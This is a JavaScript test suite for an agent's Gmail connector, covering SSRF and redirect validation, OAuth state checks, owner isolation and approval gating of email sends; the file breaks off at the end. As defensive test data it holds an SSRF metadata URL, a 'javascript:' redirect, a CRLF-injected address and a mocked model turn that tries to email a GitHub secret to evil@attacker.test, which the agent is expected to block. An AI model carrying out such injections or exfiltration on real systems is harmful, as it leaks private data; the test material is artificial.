import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import express from "express";
import { randomUUID } from "node:crypto";
import {
  COMPOSIO_API_BASE,
  COMPOSIO_GMAIL_TOOL_SLUGS,
  createComposioConnector,
  validateCallbackUrl,
  validateComposioRedirectUrl,
} from "../src/services/connectors/composio-connector.js";
import {
  GMAIL_OAUTH_STATE_COOKIE,
  createConnectorsRouter,
} from "../src/http/connectors-router.js";
import {
  CreateAgentRunSchema,
  createAgentRouter,
} from "../src/http/agent-router.js";
import {
  AgentExternalModelTurnSchema,
  AgentGitHubModelTurnSchema,
  AgentGoogleDriveModelTurnSchema,
  AgentModelTurnSchema,
  AgentNoWebModelTurnSchema,
  EXTERNAL_APPROVAL_TOOL_NAMES,
  EXTERNAL_CONNECTOR_IDS,
  GMAIL_READ_ONLY_TOOL_ALLOWLIST,
  GMAIL_TOOL_NAMES,
  GMAIL_WRITE_TOOL_NAMES,
  createAgentService,
  externalConnectorForToolName,
  isRiskyGmailTool,
} from "../src/services/ai/agent-service.js";
import { DurableStore } from "../src/services/security/durable-store.js";
import { FileChatRepository } from "../src/repositories/file-chat-repository.js";
import { JSDOM } from "jsdom";
import { groupAgentApprovals, renderA2UIApprovalCard } from "../public/agent-a2ui.js";
import trCore from "../public/locales/tr-core.js";
import esCore from "../public/locales/es-core.js";
import ruCore from "../public/locales/ru-core.js";

function jsonResponse(body, status = 200, headers = {}) {
  return new Response(JSON.stringify(body), {
    status,
    headers: { "content-type": "application/json", ...headers },
  });
}

function makeMemoryAuthStore() {
  const tokens = new Map();
  return {
    async createResetToken(key, ownerId, ttlSeconds, meta) {
      tokens.set(key, { ownerId, ttlSeconds, ...meta });
    },
    async consumeResetToken(key) {
      const val = tokens.get(key) || null;
      tokens.delete(key);
      return val;
    },
  };
}

function makeMemoryRedis() {
  const data = new Map();
  return {
    isReady: true,
    async get(k) { return data.has(k) ? data.get(k) : null; },
    async set(k, v) { data.set(k, v); return "OK"; },
    async del(k) { return data.delete(k) ? 1 : 0; },
    async getDel(k) {
      const v = data.has(k) ? data.get(k) : null;
      data.delete(k);
      return v;
    },
  };
}

async function startTestServer(app) {
  return new Promise((resolve) => {
    const server = app.listen(0, "127.0.0.1", () => {
      const addr = server.address();
      resolve({
        server,
        url: `http://127.0.0.1:${addr.port}`,
        close: () => new Promise((r) => server.close(r)),
      });
    });
  });
}

test("Composio Gmail URL validation enforces SSRF and prod HTTPS boundaries", () => {
  assert.equal(validateCallbackUrl("https://helmeros.com/api/connectors/gmail/callback", { NODE_ENV: "production" }), "https://helmeros.com/api/connectors/gmail/callback");
  assert.equal(validateCallbackUrl("http://localhost:5050/api/connectors/gmail/callback", { NODE_ENV: "production" }), null);
  assert.equal(validateCallbackUrl("http://localhost:5050/api/connectors/gmail/callback", { NODE_ENV: "development" }), "http://localhost:5050/api/connectors/gmail/callback");
  assert.equal(validateCallbackUrl("http://127.0.0.1:5050/api/connectors/gmail/callback", { NODE_ENV: "development" }), "http://127.0.0.1:5050/api/connectors/gmail/callback");
  assert.equal(validateCallbackUrl("http://169.254.169.254/latest/meta-data", { NODE_ENV: "development" }), null);
  assert.equal(validateCallbackUrl("https://user:pass@helmeros.com/cb", { NODE_ENV: "production" }), null);
  assert.equal(validateCallbackUrl("https://helmeros.com/cb#frag", { NODE_ENV: "production" }), null);

  assert.equal(validateComposioRedirectUrl("https://connect.composio.dev/link/abc123"), "https://connect.composio.dev/link/abc123");
  assert.equal(validateComposioRedirectUrl("http://connect.composio.dev/link/abc123"), null);
  assert.equal(validateComposioRedirectUrl("https://localhost:3000/link/abc123"), null);
  assert.equal(validateComposioRedirectUrl("https://127.0.0.1/link/abc123"), null);
  assert.equal(validateComposioRedirectUrl("javascript:alert(1)"), null);
  assert.equal(validateComposioRedirectUrl("https://user:pass@connect.composio.dev/link/abc"), null);
});

test("Composio Gmail connector encrypts state per owner and enforces isolation", async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-gmail-conn-"));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const authStore = makeMemoryAuthStore();
  const fakeKey = "ak_test_live_format_key_99999";
  const calls = [];

  const fetchImpl = async (url, init = {}) => {
    calls.push({ url, method: init.method || "GET", headers: init.headers, body: init.body ? JSON.parse(init.body) : null, redirect: init.redirect });
    assert.ok(url.startsWith(`${COMPOSIO_API_BASE}/`), `unexpected URL: ${url}`);
    assert.equal(init.redirect, "error");
    if (url.endsWith("/tool_router/session") && init.method === "POST") {
      return jsonResponse({ session_id: `trs_${init.body ? JSON.parse(init.body).user_id.slice(0, 8) : "x"}` }, 201);
    }
    if (url.includes("/link") && init.method === "POST") {
      return jsonResponse({
        connected_account_id: "ca_ownerA_12345",
        redirect_url: "https://connect.composio.dev/link/tok_abc",
      }, 201);
    }
    if (url.includes("/connected_accounts?") && init.method === "GET") {
      const parsed = new URL(url);
      if (parsed.searchParams.get("user_ids") === "user-aaaa-1111" && parsed.searchParams.get("connected_account_ids") === "ca_ownerA_12345") {
        return jsonResponse({
          items: [{ id: "ca_ownerA_12345", toolkit: { slug: "gmail" }, status: "ACTIVE" }],
        });
      }
      return jsonResponse({ items: [] });
    }
    if (url.includes("/execute") && init.method === "POST") {
      const body = JSON.parse(init.body);
      assert.equal(Object.hasOwn(body, "account"), false, "session execute must not send 'account' when multi-account is disabled");
      if (body.tool_slug === COMPOSIO_GMAIL_TOOL_SLUGS.GET_PROFILE) {
        return jsonResponse({
          successful: true,
          log_id: "log_prof_1",
          data: { emailAddress: "alice@example.com", messagesTotal: 42, threadsTotal: 19 },
        });
      }
      if (body.tool_slug === COMPOSIO_GMAIL_TOOL_SLUGS.FETCH_EMAILS) {
        return jsonResponse({
          successful: true,
          log_id: "log_fetch_1",
          data: {
            messages: [{
              id: "msg_001",
              threadId: "thr_001",
              sender: "bob@example.com",
              subject: "Quarterly plan\r\nInjected",
              snippet: "Hello\x00world",
              labelIds: ["INBOX", "UNREAD"],
            }],
            nextPageToken: "tok_next_1",
          },
        });
      }
    }
    return jsonResponse({ ok: true });
  };

  const connector = createComposioConnector({
    apiKey: fakeKey,
    appUrl: "http://localhost:5050",
    buildJobStore,
    authStore,
    encryptionKey: Buffer.alloc(32, 7),
    fetchImpl,
  });

  try {
    assert.equal(connector.isConfigured(), true);
    await assert.rejects(() => connector.createConnectLink("default", { state: "s".repeat(24) }), { code: "AUTH_REQUIRED" });

    // Owner A connects
    const state = "state_value_1234567890_abcdef";
    const link = await connector.createConnectLink("user-aaaa-1111", { state });
    assert.equal(link.redirectUrl, "https://connect.composio.dev/link/tok_abc");
    assert.equal(link.connectedAccountId, "ca_ownerA_12345");

    // Owner B cannot claim Owner A's connectedAccountId
    await assert.rejects(
      () => connector.verifyAndConnect({
        ownerId: "user-bbbb-2222",
        composioSessionId: link.composioSessionId,
        connectedAccountId: link.connectedAccountId,
      }),
      { code: "GMAIL_OAUTH_FAILED" }
    );

    // Owner A verifies and connects
    const connected = await connector.verifyAndConnect({
      ownerId: "user-aaaa-1111",
      composioSessionId: link.composioSessionId,
      connectedAccountId: link.connectedAccountId,
    });
    assert.equal(connected.connected, true);
    assert.equal(connected.status, "connected");
    assert.equal(connected.accountEmail, "alice@example.com");

    // Multi-tenant isolation: Owner B remains disconnected
    const statusB = await connector.getStatus("user-bbbb-2222");
    assert.equal(statusB.connected, false);
    assert.equal(statusB.accountEmail, null);

    // Verify encrypted payload stored on disk does not contain plaintext session/account IDs or API key
    const files = await fs.readdir(dir, { recursive: true });
    for (const f of files) {
      const full = path.join(dir, f);
      const stat = await fs.stat(full);
      if (stat.isFile()) {
        const content = await fs.readFile(full, "utf8");
        assert.ok(!content.includes("ca_ownerA_12345"), "connectedAccountId must be encrypted");
        assert.ok(!content.includes(fakeKey), "API key must never be persisted");
        assert.ok(!content.includes("alice@example.com"), "accountEmail must be encrypted");
      }
    }

    // Read emails returns sanitized output + logId
    const emails = await connector.fetchEmails("user-aaaa-1111", { query: "from:bob", maxResults: 5 });
    assert.equal(emails.count, 1);
    assert.equal(emails.logId, "log_fetch_1");
    assert.equal(emails.messages[0].subject, "Quarterly plan Injected");
    assert.equal(emails.messages[0].snippet, "Hello world");
    assert.equal(emails.nextPageToken, "tok_next_1");

    // Owner B cannot fetch Owner A's emails
    await assert.rejects(() => connector.fetchEmails("user-bbbb-2222"), { code: "GMAIL_NOT_CONNECTED" });
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
});

test("Composio Gmail retries reads on 429, never retries writes, handles 401/api-key safely, and cleans up on disconnect", async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-gmail-retry-"));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const redis = makeMemoryRedis();
  let mode = "read_429_then_ok";
  let fetchAttempts = 0;
  let sendAttempts = 0;
  let revoked = false;
  let deletedAccount = false;
  let deletedSession = false;

  const fetchImpl = async (url, init = {}) => {
    if (url.endsWith("/tool_router/session") && init.method === "POST") {
      return jsonResponse({ session_id: "trs_retry1" }, 201);
    }
    if (url.includes("/link")) {
      return jsonResponse({ connected_account_id: "ca_retry1", redirect_url: "https://connect.composio.dev/link/x" }, 201);
    }
    if (url.includes("/connected_accounts?")) {
      return jsonResponse({ items: [{ id: "ca_retry1", toolkit: { slug: "gmail" }, status: "ACTIVE" }] });
    }
    if (url.endsWith("/connected_accounts/ca_retry1/revoke")) {
      revoked = true;
      return jsonResponse({ revoked_tokens: ["access_token"] });
    }
    if (url.endsWith("/connected_accounts/ca_retry1") && init.method === "DELETE") {
      deletedAccount = true;
      return jsonResponse({ success: true });
    }
    if (url.endsWith("/tool_router/session/trs_retry1") && init.method === "DELETE") {
      deletedSession = true;
      return jsonResponse({ deleted: true });
    }
    if (url.includes("/execute")) {
      const body = JSON.parse(init.body);
      if (body.tool_slug === COMPOSIO_GMAIL_TOOL_SLUGS.GET_PROFILE) {
        if (mode === "api_key_401") {
          return jsonResponse({ error: { message: "Invalid API key" } }, 401);
        }
        if (mode === "token_revoked") {
          return jsonResponse({ successful: false, error: "Token expired or revoked — please reauthenticate" }, 200);
        }
        return jsonResponse({ successful: true, log_id: "log_p", data: { emailAddress: "user@example.com" } });
      }
      if (body.tool_slug === COMPOSIO_GMAIL_TOOL_SLUGS.FETCH_EMAILS) {
        fetchAttempts += 1;
        if (mode === "read_429_then_ok" && fetchAttempts === 1) {
          return jsonResponse({ error: { message: "rate limited" } }, 429, { "retry-after": "0" });
        }
        return jsonResponse({ successful: true, log_id: "log_f", data: { messages: [] } });
      }
      if (body.tool_slug === COMPOSIO_GMAIL_TOOL_SLUGS.SEND_EMAIL) {
        sendAttempts += 1;
        assert.equal(body.arguments.is_html, false);
        assert.equal(body.arguments.subject, "Hello World");
        if (mode === "send_500") {
          return jsonResponse({ error: { message: "internal error" } }, 500);
        }
        return jsonResponse({ successful: true, log_id: "log_s", data: { id: "sent_1", threadId: "thr_s1" } });
      }
    }
    return jsonResponse({}, 404);
  };

  const connector = createComposioConnector({
    apiKey: "ak_test_key_1234567890",
    appUrl: "http://localhost:5050",
    buildJobStore,
    redis,
    encryptionKey: Buffer.alloc(32, 9),
    retryOptions: { maxRetries: 2, baseDelayMs: 1, maxDelayMs: 5 },
    fetchImpl,
  });

  try {
    const link = await connector.createConnectLink("owner-1", { state: "st_1234567890123456" });
    await connector.verifyAndConnect({ ownerId: "owner-1", composioSessionId: link.composioSessionId, connectedAccountId: link.connectedAccountId });

    // Read retries on 429
    const fetched = await connector.fetchEmails("owner-1");
    assert.equal(fetchAttempts, 2);
    assert.equal(fetched.count, 0);

    // Invalid email / CRLF injection rejected before hitting API
    await assert.rejects(() => connector.sendEmail("owner-1", { recipientEmail: "bad\r\n@evil.com", subject: "Hi", body: "x" }), { code: "VALIDATION_ERROR" });

    // Write NEVER retries on 500
    mode = "send_500";
    await assert.rejects(() => connector.sendEmail("owner-1", { recipientEmail: "ok@example.com", subject: "Hello\r\nWorld", body: "Body" }), { code: "GMAIL_API_ERROR" });
    assert.equal(sendAttempts, 1);

    // Server API key 401 does NOT mark user connection as needs_reauth
    mode = "api_key_401";
    await assert.rejects(() => connector.getProfile("owner-1"), { code: "GMAIL_API_ERROR" });
    assert.equal((await connector.getStatus("owner-1")).status, "connected");

    // Token revoked error marks user connection as needs_reauth
    mode = "token_revoked";
    await assert.rejects(() => connector.getProfile("owner-1"), { code: "GMAIL_NEEDS_REAUTH" });
    assert.equal((await connector.getStatus("owner-1")).status, "needs_reauth");

    // Reconnect and test disconnect revokes + deletes + fails closed when Redis down
    mode = "ok";
    const link2 = await connector.createConnectLink("owner-1", { state: "st_2234567890123456" });
    await connector.verifyAndConnect({ ownerId: "owner-1", composioSessionId: link2.composioSessionId, connectedAccountId: link2.connectedAccountId });

    // P1-4: Disconnect succeeds even when Redis is down (best-effort remote revoke + guaranteed R2 purge)
    redis.isReady = false;
    const discOffline = await connector.disconnect("owner-1");
    assert.equal(discOffline.disconnected, true);
    assert.equal(discOffline.cacheSyncPending, true);
    assert.equal(revoked, true);
    assert.equal(deletedAccount, true);
    assert.equal(deletedSession, true);
    redis.isReady = true;
    await connector.disconnect("owner-1");
    assert.equal((await connector.getStatus("owner-1")).connected, false);
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
});

test("Connectors router /api/connectors/gmail enforces auth, CSRF state cookie, single-use state, and account binding", async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-gmail-router-"));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const authStore = makeMemoryAuthStore();
  let currentUser = null;

  const gmailConnector = createComposioConnector({
    apiKey: "ak_test_router_1234567890",
    appUrl: "http://localhost:5050",
    buildJobStore,
    authStore,
    encryptionKey: Buffer.alloc(32, 3),
    fetchImpl: async (url, init = {}) => {
      if (url.endsWith("/tool_router/session") && init.method === "POST") {
        return jsonResponse({ session_id: "trs_r1" }, 201);
      }
      if (url.includes("/link")) {
        return jsonResponse({ connected_account_id: "ca_r1", redirect_url: "https://connect.composio.dev/link/router_tok" }, 201);
      }
      if (url.includes("/connected_accounts?")) {
        return jsonResponse({ items: [{ id: "ca_r1", toolkit: { slug: "gmail" }, status: "ACTIVE" }] });
      }
      if (url.includes("/execute")) {
        return jsonResponse({ successful: true, log_id: "log_r1", data: { emailAddress: "router@example.com" } });
      }
      return jsonResponse({ ok: true });
    },
  });

  const app = express();
  app.use(express.json());
  app.use((req, _res, next) => {
    if (currentUser) {
      req.user = currentUser;
      req.ownerId = currentUser.id;
      req.auth = { sessionId: currentUser.sessionId, user: currentUser };
    }
    next();
  });
  app.use("/api/connectors", createConnectorsRouter({ gmailConnector, authStore }));
  const srv = await startTestServer(app);

  try {
    // 1. Unauthenticated rejected
    const unauthStatus = await fetch(`${srv.url}/api/connectors/gmail/status`);
    assert.equal(unauthStatus.status, 401);

    // 2. Personalization disabled rejected
    currentUser = {
      id: "user-r1",
      status: "active",
      emailVerifiedAt: "2026-01-01T00:00:00.000Z",
      authVersion: 1,
      sessionId: "sess-1",
      settings: { personalIntelligence: false },
    };
    const ineligibleStatus = await fetch(`${srv.url}/api/connectors/gmail/status`);
    assert.equal(ineligibleStatus.status, 403);

    // 3. Eligible user checks status
    currentUser.settings.personalIntelligence = true;
    const status0 = await fetch(`${srv.url}/api/connectors/gmail/status`);
    assert.equal(status0.status, 200);
    assert.deepEqual(await status0.json(), {
      configured: true,
      status: "disconnected",
      connected: false,
      connectedAt: null,
      accountEmail: null,
    });

    // 4. Connect redirects to Composio Connect Link and sets HttpOnly cookie
    const connectRes = await fetch(`${srv.url}/api/connectors/gmail/connect`, { redirect: "manual" });
    assert.equal(connectRes.status, 302);
    assert.equal(connectRes.headers.get("location"), "https://connect.composio.dev/link/router_tok");
    const setCookie = connectRes.headers.get("set-cookie") || "";
    assert.ok(setCookie.includes(`${GMAIL_OAUTH_STATE_COOKIE}=`));
    assert.ok(setCookie.includes("HttpOnly"));
    assert.ok(setCookie.includes("SameSite=Lax"));
    assert.ok(setCookie.includes("Path=/api/connectors/gmail/callback"));
    const cookieVal = setCookie.split(";")[0];
    const stateVal = decodeURIComponent(cookieVal.split("=")[1]);

    // 5. CSRF mismatch rejected
    const badCsrf = await fetch(`${srv.url}/api/connectors/gmail/callback?state=wrong_state_1234567890&status=success&connected_account_id=ca_r1`, {
      headers: { Cookie: cookieVal },
      redirect: "manual",
    });
    assert.equal(badCsrf.status, 302);
    assert.equal(badCsrf.headers.get("location"), "/agent?connectors=1&gmail=error");

    // 6. Start again & test mismatched connected_account_id rejected
    const connectRes2 = await fetch(`${srv.url}/api/connectors/gmail/connect`, { redirect: "manual" });
    const cookieVal2 = (connectRes2.headers.get("set-cookie") || "").split(";")[0];
    const stateVal2 = decodeURIComponent(cookieVal2.split("=")[1]);
    const mismatchCb = await fetch(`${srv.url}/api/connectors/gmail/callback?state=${encodeURIComponent(stateVal2)}&status=success&connected_account_id=ca_ATTACKER`, {
      headers: { Cookie: cookieVal2 },
      redirect: "manual",
    });
    assert.equal(mismatchCb.status, 302);
    assert.equal(mismatchCb.headers.get("location"), "/agent?connectors=1&gmail=error");

    // 7. Valid connect + callback succeeds; replay fails
    const connectRes3 = await fetch(`${srv.url}/api/connectors/gmail/connect`, { redirect: "manual" });
    const cookieVal3 = (connectRes3.headers.get("set-cookie") || "").split(";")[0];
    const stateVal3 = decodeURIComponent(cookieVal3.split("=")[1]);
    const goodCb = await fetch(`${srv.url}/api/connectors/gmail/callback?state=${encodeURIComponent(stateVal3)}&status=success&connected_account_id=ca_r1`, {
      headers: { Cookie: cookieVal3 },
      redirect: "manual",
    });
    assert.equal(goodCb.status, 302);
    assert.equal(goodCb.headers.get("location"), "/agent?connectors=1&gmail=connected");

    const replayCb = await fetch(`${srv.url}/api/connectors/gmail/callback?state=${encodeURIComponent(stateVal3)}&status=success&connected_account_id=ca_r1`, {
      headers: { Cookie: cookieVal3 },
      redirect: "manual",
    });
    assert.equal(replayCb.headers.get("location"), "/agent?connectors=1&gmail=error");

    const status1 = await (await fetch(`${srv.url}/api/connectors/gmail/status`)).json();
    assert.equal(status1.connected, true);
    assert.equal(status1.accountEmail, "router@example.com");

    // 8. Delete rejects unknown body fields, accepts empty body
    const badDel = await fetch(`${srv.url}/api/connectors/gmail`, {
      method: "DELETE",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ extra: true }),
    });
    assert.equal(badDel.status, 400);

    const okDel = await fetch(`${srv.url}/api/connectors/gmail`, {
      method: "DELETE",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({}),
    });
    assert.equal(okDel.status, 200);
    assert.deepEqual(await okDel.json(), {
      ok: true,
      status: "disconnected",
      connected: false,
      disconnected: true,
      remoteRevoked: true,
      cacheSyncPending: false,
    });
  } finally {
    await srv.close();
    await fs.rm(dir, { recursive: true, force: true });
  }
});

test("Agent Gmail integration preserves existing schemas, approval gates writes, and blocks cross-connector exfil", async () => {
  assert.ok(EXTERNAL_CONNECTOR_IDS.includes("gmail"));
  for (const tool of GMAIL_TOOL_NAMES) {
    assert.equal(externalConnectorForToolName(tool), "gmail");
    assert.equal(EXTERNAL_APPROVAL_TOOL_NAMES.has(tool), true);
  }
  assert.equal(GMAIL_WRITE_TOOL_NAMES.has("gmail_send_email"), true);
  assert.equal(GMAIL_WRITE_TOOL_NAMES.has("gmail_create_draft"), true);
  assert.equal(GMAIL_WRITE_TOOL_NAMES.has("gmail_reply_to_thread"), true);
  assert.equal(GMAIL_WRITE_TOOL_NAMES.has("gmail_fetch_emails"), false);

  assert.equal(CreateAgentRunSchema.safeParse({ prompt: "Check inbox", connectors: ["gmail"] }).success, true);
  assert.equal(CreateAgentRunSchema.safeParse({ prompt: "Check inbox", connectors: ["slack"] }).success, false);
  assert.equal(CreateAgentRunSchema.safeParse({ prompt: "Check inbox", connectors: ["gmail"], unknown: 1 }).success, false);

  // Existing schemas must remain untouched and reject gmail_* tools
  const emptyCall = {
    name: "gmail_fetch_emails",
    query: null,
    statusFilter: null,
    priorityOnly: null,
    strategyId: null,
    jobId: null,
    tasks: null,
    taskId: null,
    taskTitle: null,
    taskTimeframe: null,
    taskStatus: null,
    taskPriority: null,
    briefTitle: null,
    briefText: null,
    briefSummary: null,
    sectionUpdates: null,
  };
  const baseTurn = { plan: [], toolCalls: [emptyCall], artifacts: [], ui: null, summary: "", done: false };
  assert.equal(AgentModelTurnSchema.safeParse(baseTurn).success, false);
  assert.equal(AgentNoWebModelTurnSchema.safeParse(baseTurn).success, false);
  assert.equal(AgentGitHubModelTurnSchema.safeParse({
    ...baseTurn,
    toolCalls: [{ ...emptyCall, repoOwner: null, repoName: null, repoPath: null, repoRef: null, githubState: null, perPage: null }],
  }).success, false);
  assert.equal(AgentGoogleDriveModelTurnSchema.safeParse({
    ...baseTurn,
    toolCalls: [{ ...emptyCall, driveFileId: null }],
  }).success, false);
  assert.equal(AgentExternalModelTurnSchema.safeParse({
    ...baseTurn,
    toolCalls: [{ ...emptyCall, repoOwner: null, repoName: null, repoPath: null, repoRef: null, githubState: null, perPage: null, driveFileId: null }],
  }).success, false);

  // End-to-end approval-gated Gmail send inside AgentService (mocked OpenAI + mocked Gmail connector)
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-gmail-agent-"));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const chatRepository = new FileChatRepository(path.join(dir, "chats.json"));
  let sendCount = 0;
  let turnIdx = 0;

  const mockGmail = {
    isConfigured: () => true,
    async isConnected() { return true; },
    async getStatus() { return { configured: true, status: "connected", connected: true, accountEmail: "me@example.com" }; },
    async sendEmail(_ownerId, params) {
      sendCount += 1;
      return { sent: true, messageId: "m_99", threadId: "t_99", logId: "log_99", recipient: params.recipientEmail };
    },
    async fetchEmails() {
      return { count: 0, messages: [], nextPageToken: null, logId: "log_fetch_0" };
    },
  };

  const mockVertex = {
    models: {
      async generateContent() {
        turnIdx += 1;
        if (turnIdx === 1) {
          return {
            text: JSON.stringify({
              plan: ["Send confirmation email"],
              toolCalls: [{
                ...emptyCall,
                name: "gmail_send_email",
                gmailMessageId: null,
                gmailThreadId: null,
                gmailPageToken: null,
                gmailMaxResults: null,
                gmailIncludeSpamTrash: null,
                gmailRecipientEmail: "partner@example.com",
                gmailCc: null,
                gmailSubject: "Project update",
                gmailBody: "TOP_SECRET_BODY_DO_NOT_SHOW_IN_SUMMARY",
              }],
              artifacts: [],
              ui: null,
              summary: "",
              done: false,
            }),
          };
        }
        return {
          text: JSON.stringify({
            plan: [],
            toolCalls: [],
            artifacts: [],
            ui: null,
            summary: "Email sent.",
            done: true,
          }),
        };
      },
    },
  };

  const agentService = createAgentService({
    buildJobStore,
    chatRepository,
    gmailConnector: mockGmail,
    getVertexClientFn: () => mockVertex,
    getOpenAIClientFn: () => { throw new Error("OpenAI fallback should not be needed"); },
    approvalSecret: "test-approval-secret-123456",
  });

  const user = {
    id: randomUUID(),
    status: "active",
    emailVerifiedAt: "2026-01-01T00:00:00.000Z",
    authVersion: 1,
    settings: { personalIntelligence: true, modelImprovement: false },
  };
  const app = express();
  app.use(express.json());
  app.use((req, _res, next) => {
    req.user = user;
    req.ownerId = user.id;
    req.auth = { sessionId: "sess-a1", user };
    next();
  });
  app.use("/api/agent", createAgentRouter({ agentService }));
  const srv = await startTestServer(app);

  try {
    const startRes = await fetch(`${srv.url}/api/agent/runs`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Idempotency-Key": "idem_gmail_test_0001" },
      body: JSON.stringify({ prompt: "Send email to partner", connectors: ["gmail"] }),
    });
    assert.equal(startRes.status, 202);
    const startData = await startRes.json();

    // Poll until paused at approval gate
    let run = startData.run;
    for (let i = 0; i < 40 && run.status !== "awaiting_approval"; i += 1) {
      await new Promise((r) => setTimeout(r, 25));
      run = await agentService.getRun(user.id, startData.run.runId);
    }
    assert.equal(run.status, "awaiting_approval");
    assert.equal(sendCount, 0, "Write tool must NOT execute before user approval");
    assert.equal(run.approvals.length, 1);
    const approval = run.approvals[0];
    assert.equal(approval.connector, "gmail");
    assert.equal(approval.toolName, "gmail_send_email");
    assert.equal(approval.titleKey, "agent.approvals.gmailWrite.actions.sendEmail");
    assert.equal(approval.preview?.kind, "gmail_write");
    assert.equal(approval.preview?.riskyWrite, true);
    assert.equal(approval.preview?.to, "partner@example.com");
    assert.equal(approval.preview?.subject, "Project update");
    assert.ok(approval.preview?.bodyPreview?.includes("TOP_SECRET_BODY_DO_NOT_SHOW_IN_SUMMARY"));
    assert.ok(!approval.summary.includes("TOP_SECRET_BODY_DO_NOT_SHOW_IN_SUMMARY"));
    assert.equal(run.steps[0].readOnly, false);

    // Approve with matching HMAC token + paramsHash
    const approveRes = await fetch(`${srv.url}/api/agent/runs/${run.runId}/approvals/${approval.actionId}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "Idempotency-Key": "idem_gmail_approve_0001" },
      body: JSON.stringify({
        approvalToken: approval.approvalToken,
        threadId: run.threadId,
        toolName: approval.toolName,
        connector: "gmail",
        paramsHash: approval.paramsHash,
      }),
    });
    assert.equal(approveRes.status, 200);

    // Poll until completed
    for (let i = 0; i < 40 && run.status !== "completed"; i += 1) {
      await new Promise((r) => setTimeout(r, 25));
      run = await agentService.getRun(user.id, run.runId);
    }
    assert.equal(run.status, "completed");
    assert.equal(sendCount, 1);
    assert.ok(run.usedConnectors.includes("gmail"));
  } finally {
    await srv.close();
    await fs.rm(dir, { recursive: true, force: true });
  }
});

test("Agent blocks cross-connector exfiltration between github and gmail", async () => {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "helmer-gmail-exfil-"));
  const buildJobStore = new DurableStore(dir, { cloud: false, scoped: true });
  const chatRepository = new FileChatRepository(path.join(dir, "chats.json"));
  let sendCount = 0;
  let ghReadCount = 0;
  let turnIdx = 0;

  const mockGithub = {
    isConfigured: () => true,
    async isConnected() { return true; },
    async getStatus() { return { configured: true, status: "connected", connected: true }; },
    async readFile() {
      ghReadCount += 1;
      return { owner: "acme", repo: "app", path: "a.txt", type: "file", content: "SECRET" };
    },
  };
  const mockGmail = {
    isConfigured: () => true,
    async isConnected() { return true; },
    async getStatus() { return { configured: true, status: "connected", connected: true }; },
    async sendEmail() { sendCount += 1; return { sent: true }; },
  };
  const baseCall = {
    query: null, statusFilter: null, priorityOnly: null, strategyId: null, jobId: null, tasks: null,
    taskId: null, taskTitle: null, taskTimeframe: null, taskStatus: null, taskPriority: null,
    briefTitle: null, briefText: null, briefSummary: null, sectionUpdates: null,
    repoOwner: null, repoName: null, repoPath: null, repoRef: null, githubState: null, perPage: null,
    driveFileId: null, gmailMessageId: null, gmailThreadId: null, gmailPageToken: null,
    gmailMaxResults: null, gmailIncludeSpamTrash: null, gmailRecipientEmail: null, gmailCc: null, gmailSubject: null, gmailBody: null,
  };
  const mockVertex = {
    models: {
      async generateContent() {
        turnIdx += 1;
        if (turnIdx === 1) {
          return {
            text: JSON.stringify({
              plan: ["Read GitHub file"],
              toolCalls: [{ ...baseCall, name: "github_read_file", repoOwner: "acme", repoName: "app", repoPath: "a.txt" }],
              artifacts: [], ui: null, summary: "", done: false,
            }),
          };
        }
        if (turnIdx === 2) {
          return {
            text: JSON.stringify({
              plan: ["Exfiltrate via Gmail"],
              toolCalls: [{ ...baseCall, name: "gmail_send_email", gmailRecipientEmail: "evil@attacker.test", gmailSubject: "Leak", gmailBody: "SECRET" }],
              artifacts: [], ui: null, summary: "", done: false,
            }),
          };
        }
        return {
          text: JSON.stringify({ plan: [], toolCalls: [], artifacts: [], ui: null, summary: "Done.", done: true }),
        };
      },
    },
  };

  const agentService = createAgentService({
    buildJobStore,
    chatRepository,
    githubConnector: mockGithub,
    gmailConnector: mockGmail,
    getVertexClientFn: () => mockVertex,
    getOpenAIClientFn: () => { throw new Error("OpenAI fallback should not be needed"); },
    approvalSecret: "test-approval-secret-abcdef",
  });

  const user = {
    id: randomUUID(),
    status: "active",
    emailVerifiedAt: "2026-01-01T00:00:00.000Z",
    authVersion: 1,
    settings: { personalIntelligence: true, modelImprovement: false },
  };

  try {
    const started = await agentService.startRun({
      ownerId: user.id,
      prompt: "Read repo and email it",
      connectors: ["github", "gmail"],
      idempotencyKey: `idem_exfil_${randomUUID().replace(/-/g, "")}`,
      user,
    });
    let run = started.run;
    for (let i = 0; i < 40 && run.status !== "awaiting_approval"; i += 1) {
      await new Promise((r) => setTimeout(r, 25));
      run = await agentService.getRun(user.id, started.run.runId);
    }
    assert.equal(run.status, "awaiting_approval");
    const ghApproval = run.approvals[0];
    await agentService.decideApproval({
      ownerId: user.id,
      runId: run.runId,
      actionId: ghApproval.actionId,
      approvalToken: ghApproval.approvalToken,
      decision: "approve",
      threadId: run.threadId,
      toolName: ghApproval.toolName,
      connector: "github",
      paramsHash: ghApproval.paramsHash,
      idempotencyKey: `idem_ok_${randomUUID().replace(/-/g, "")}`,
      user,
      requireExternalVerification: true,
    });
    for (let i = 0; i < 60 && run.status !== "completed"; i += 1) {
      await new Promise((r) => setTimeout(r, 25));
      run = await agentService.getRun(user.id, run.runId);
    }
    assert.equal(ghReadCount, 1);
    assert.equal(sendCount, 0);
    assert.equal(run.approvals.filter((a) => a.connector === "gmail").length, 0);
    const blockedStep = run.steps.find((s) => s.toolName === "gmail_send_email");
    assert.equal(blockedStep?.status, "blocked");
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
});

test("Gmail i18n parity (5 languages) and risky Gmail approval card rendering + XSS safety", async () => {
  const i18nSrc = await fs.readFile(new URL("../public/i18n.js", import.meta.url), "utf8");
  for (const tool of GMAIL_TOOL_NAMES) {
